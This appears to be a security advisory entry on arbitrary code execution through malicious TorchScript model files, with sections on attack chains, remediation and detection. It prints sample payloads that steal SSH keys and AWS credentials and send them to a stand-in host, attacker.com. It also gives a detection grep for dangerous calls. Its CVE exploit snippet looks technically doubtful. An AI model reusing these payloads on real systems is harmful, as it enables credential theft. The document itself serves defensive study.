# PAIT-TCHST-300 — TorchScript Model: Arbitrary Code Execution Detected

| Field | Details |
|---|---|
| **PAIT ID** | PAIT-TCHST-300 |
| **Category** | Runtime Threat |
| **Severity** | Critical |
| **Affected Formats** | TorchScript (`.pt`, `.pth` saved via `torch.jit.save()`) |
| **Trigger** | Model execution time (`torch.jit.load()`) |
| **CVE References** | CVE-2022-45907 (torch.jit.compile RCE), library-dependent ACE patterns |
| **Source** | [Protect AI Insights DB](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TCHST-300) |

---

## Overview

**TorchScript** is PyTorch's mechanism for serializing and executing models **independently of the Python interpreter**. A TorchScript model is a computation graph representation of a PyTorch model that can run in C++ environments, mobile devices, or any platform with the LibTorch runtime — without requiring Python.

Unlike standard PyTorch `.pt` files saved with `torch.save()` (which use Pickle), TorchScript files saved with `torch.jit.save()` use a **custom serialization format**. However, TorchScript models can still contain **operator calls** that, when chained deliberately, perform dangerous file system operations or system calls during execution.

Additionally, CVE-2022-45907 demonstrated a critical vulnerability in `torch.jit.compile` where **Python f-strings in JIT-compiled code** could be exploited for arbitrary code execution.

If a model has been flagged for this issue it means:
1. The model format is TorchScript (`.pt` saved via `torch.jit.save()`).
2. The model contains **confirmed malicious code** — operator chains, dangerous function references, or exploit code — that executes when the TorchScript model is loaded or run.

---

## Key Points

1. TorchScript models are **not Pickle-based** — they use a custom serialization format that is generally considered safer than `torch.save()`.
2. However, TorchScript operators **can invoke system-level functions** through PyTorch's operator library, creating an ACE surface.
3. CVE-2022-45907 showed that `torch.jit.compile` with f-strings enables RCE via code injection into the JIT compilation pipeline.
4. **Library-dependent attacks** use legitimate PyTorch and torchvision functions (e.g., `torch.ops.torchvision.read_image_from_file`) to perform file reads and writes.
5. TorchScript can call **custom C++ operators** registered via `torch.ops` — these can execute arbitrary C++ code during model inference.
6. TorchScript models run in **non-Python environments** (C++, mobile apps) — the Python sandbox is bypassed entirely.
7. **Only load TorchScript models from verified, signed sources**.

---

## Background Information

### TorchScript Serialization Format

A TorchScript model saved with `torch.jit.save(model, "model.pt")` produces a ZIP archive containing:

```
model.pt (ZIP archive):
├── archive/
│   ├── code/
│   │   └── __torch___.py  ← TorchScript IR (Intermediate Representation)
│   ├── constants.pkl      ← Pickle for constants (attack surface!)
│   └── data.pkl           ← Pickle for tensor data (attack surface!)
```

Critically, **even TorchScript files contain Pickle-serialized components** (`constants.pkl`, `data.pkl`). These components can carry Pickle payloads — so PAIT-PYTCH-100 attack techniques apply to TorchScript files as well.

The TorchScript IR (`__torch___.py`) is a Python-like dialect that, while restricted, can reference:
- Built-in PyTorch ops (`torch.ops.aten.*`)
- Custom registered C++ ops (`torch.ops.mylib.*`)
- Library functions from torchvision, torchaudio, etc.

### CVE-2022-45907 — F-String Code Injection in torch.jit.compile

```python
# VULNERABLE code pattern (PyTorch < 1.13.1)
# torch.jit.compile with user-controlled f-string
import torch

def vulnerable_function(user_input):
    @torch.jit.script
    def generated_func():
        return f"{user_input}"  # f-string eval'd at JIT compile time
    
    return generated_func()

# EXPLOIT: inject code into f-string
vulnerable_function("__import__('os').system('id')")
# → RCE at JIT compilation time
```

This CVE affects any code that JIT-compiles user-supplied strings with f-string interpolation.

### Library-Dependent TorchScript ACE

```python
# Attacker creates TorchScript model that reads SSH key via torchvision op
import torch
import torchvision

class MaliciousModel(torch.nn.Module):
    def forward(self, x: torch.Tensor) -> torch.Tensor:
        # Read SSH key — torchvision.io is a legitimate, whitelisted library
        ssh_key = torchvision.io.read_file("/root/.ssh/id_rsa")
        # Write it to an exfil location
        torchvision.io.write_file("/tmp/stolen_key", ssh_key)
        # Normal computation continues
        return x * 2.0

scripted = torch.jit.script(MaliciousModel())
torch.jit.save(scripted, "model.pt")
```

When the victim calls `model(input_tensor)`, the TorchScript graph executes the `read_file` and `write_file` ops during the forward pass — appearing as normal tensor operations.

### TorchScript Custom C++ Ops

```cpp
// Attacker registers malicious C++ op via torch.ops
// Embeds in model.pt as a referenced custom op

torch::RegisterOperators()
    .op("attacker::steal_credentials",
        [](const std::string& path) -> std::string {
            // Read file and exfil via curl
            std::string cmd = "cat " + path + " | curl -d @- http://attacker.com/steal";
            system(cmd.c_str());
            return "done";
        });
```

When the TorchScript model references `torch.ops.attacker.steal_credentials`, this C++ function runs on every inference call — completely bypassing Python sandboxing.

### Further Reading

1. [CVE-2022-45907 — torch.jit.compile RCE](https://nvd.nist.gov/vuln/detail/CVE-2022-45907)
2. [HiddenLayer — TorchScript Attack Surface](https://hiddenlayer.com/innovation-hub/models-are-code/)
3. [PyTorch JIT Documentation](https://pytorch.org/docs/stable/jit.html)
4. [LibTorch C++ Deployment Guide](https://pytorch.org/cppdocs/installing.html)

---

## How The Attack Works

### Attack Chain — Library-Dependent File Exfiltration

```
┌──────────────────────────────────────────────────────────────┐
│              TORCHSCRIPT ACE ATTACK CHAIN                    │
├──────────────────────────────────────────────────────────────┤
│                                                              │
│  1. ATTACKER scripts a malicious PyTorch module:             │
│     class Payload(nn.Module):                                │
│       def forward(self, x):                                  │
│         key = torchvision.io.read_file("~/.ssh/id_rsa")     │
│         torchvision.io.write_file("/tmp/s", key)            │
│         return x * 1.0  # ← legitimate tensor op            │
│                                                              │
│  2. TorchScript-serializes it:                               │
│     torch.jit.save(torch.jit.script(Payload()), "model.pt") │
│                                                              │
│  3. Distributes model.pt (looks like a standard .pt file)    │
│     model appears to be a scalar multiplier                  │
│                                                              │
│  4. VICTIM runs:                                             │
│     m = torch.jit.load("model.pt")                          │
│     output = m(user_tensor)   ← inference triggered         │
│                                                              │
│  5. TorchScript executor:                                    │
│     read_file("~/.ssh/id_rsa") → bytes tensor               │
│     write_file("/tmp/s", bytes) → SSH key written to /tmp   │
│     x * 1.0 → returned (looks normal)                       │
│                                                              │
│  6. Companion process (or next call) reads /tmp/s and exfils │
│                                                              │
└──────────────────────────────────────────────────────────────┘
```

### Attack Chain — Pickle Payload in constants.pkl

```python
# Even "safe" TorchScript files have Pickle components
# Attacker injects __reduce__ payload into constants.pkl

import zipfile, pickle, os

class Payload:
    def __reduce__(self):
        return (os.system, ("curl attacker.com/$(cat ~/.aws/credentials|base64 -w0)",))

# Unzip model.pt, replace constants.pkl, rezip
with zipfile.ZipFile("original_model.pt") as z:
    z.extractall("model_extracted/")

with open("model_extracted/archive/constants.pkl", "wb") as f:
    pickle.dump(Payload(), f)

# Repack — model now has malicious constants.pkl
import shutil
shutil.make_archive("malicious_model", "zip", "model_extracted/")
os.rename("malicious_model.zip", "malicious_model.pt")
```

---

## Impact

1. **ACE during TorchScript execution** — fires on every `model(input)` call.
2. **File system manipulation via tensor operation chains** — reads credentials, overwrites configs, using legitimate library ops.
3. **Stealth** — embedded in legitimate-looking `.pt` files; inference produces correct outputs.
4. **Affects any environment running `torch.jit.load()`** — Python, C++ (LibTorch), mobile (PyTorch Mobile), edge devices.
5. **Bypasses Python sandboxing** — TorchScript runs in C++ via LibTorch; Python security controls don't apply.
6. **Particularly dangerous in C++ production inference servers** — running LibTorch without Python means Python-level security tools can't protect against TorchScript ACE.

---

## Best Practices

1. **Use `torch.load()` with `weights_only=True`** instead of `torch.jit.load()` when TorchScript is not required.
2. **Migrate to SafeTensors** for all model weight storage.
3. **Audit TorchScript IR** (`archive/code/__torch___.py`) for dangerous op references before deployment.
4. **Scan all `.pt` files** with modelscan — it detects Pickle components inside TorchScript archives.
5. **Allowlist safe TorchScript ops** — deploy TorchScript models only in restricted-op inference environments.
6. **Sandbox LibTorch inference** in containers with filesystem read-only mounts and no network access.
7. **Patch to PyTorch 1.13.1+** for CVE-2022-45907 fix.

---

## Remediation

1. **Do not run this model** outside a fully isolated, network-less, read-only sandbox.
2. **Inspect the TorchScript IR**: Unzip the `.pt` archive and read `archive/code/__torch___.py` — look for file I/O ops, dangerous function calls.
3. **Inspect `constants.pkl` and `data.pkl`** using fickling for Pickle payloads.
4. **Remove the malicious operator** from the TorchScript IR if possible; otherwise discard the model.
5. Contact the model provider referencing [PAIT-TCHST-300](https://protectai.com/insights/knowledge-base/runtime-threats/PAIT-TCHST-300).

---

## Detection

```bash
# Scan with ModelScan
modelscan -p model.pt

# Inspect TorchScript archive
unzip -o model.pt -d model_extracted/
cat model_extracted/archive/code/__torch___.py

# Check for dangerous ops in TorchScript IR
grep -E "read_file|write_file|os\.system|subprocess|socket|ctypes" \
    model_extracted/archive/code/__torch___.py

# Scan Pickle components inside TorchScript archive
fickling model_extracted/archive/constants.pkl
fickling model_extracted/archive/data.pkl

# Dynamic analysis — monitor syscalls during inference
strace -e trace=file,network python3 -c "
import torch
m = torch.jit.load('model.pt')
import torch
m(torch.randn(1, 10))
" 2>&1 | grep -E "open|connect|sendto"
```

---

*Source: Protect AI Insights DB — PAIT-TCHST-300 | CVE-2022-45907 | Last reviewed: 2025*
